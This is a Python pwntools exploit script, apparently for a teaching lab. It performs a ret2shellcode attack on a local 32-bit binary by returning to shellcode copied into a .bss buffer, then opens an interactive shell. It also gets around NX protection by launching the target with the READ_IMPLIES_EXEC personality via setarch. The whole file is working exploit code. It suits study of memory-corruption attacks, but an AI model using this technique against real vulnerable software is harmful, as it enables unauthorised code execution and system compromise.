#!/usr/bin/env python3
"""ret2shellcode: copy 25-byte shellcode into buf2, then return to buf2.

On the native WSL2 kernel used for validation, modern NX keeps the .bss buf2
page non-executable (rw-p), so returning there directly raises SIGSEGV(-11).
The original 116-byte payload succeeds unchanged when the target is launched
with the Linux READ_IMPLIES_EXEC personality (`setarch i386 -X`), which makes
readable pages executable as on the older teaching environment. No target or
payload byte is modified by this launch option.
"""
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2SHELLCODE_TARGET
    payload = payloads.build_ret2shellcode()
    log.info("target=%s payload=%d bytes shellcode=%d bytes", target, len(payload), len(payloads.SHELLCODE))
    log.info("shellcode=%s", payloads.SHELLCODE.hex())
    log.info("return address -> buf2 %#x", payloads.RET2SHELLCODE_BUF2)
    # Native WSL2 / modern kernel: enable READ_IMPLIES_EXEC for the guest.
    # The original 116-byte exploit is unchanged.
    argv = ["setarch", "i386", "-X", str(target)]
    log.info("launch argv=%r", argv)
    sh = process(argv)
    sh.sendline(payload)
    sh.interactive()


if __name__ == "__main__":
    main()
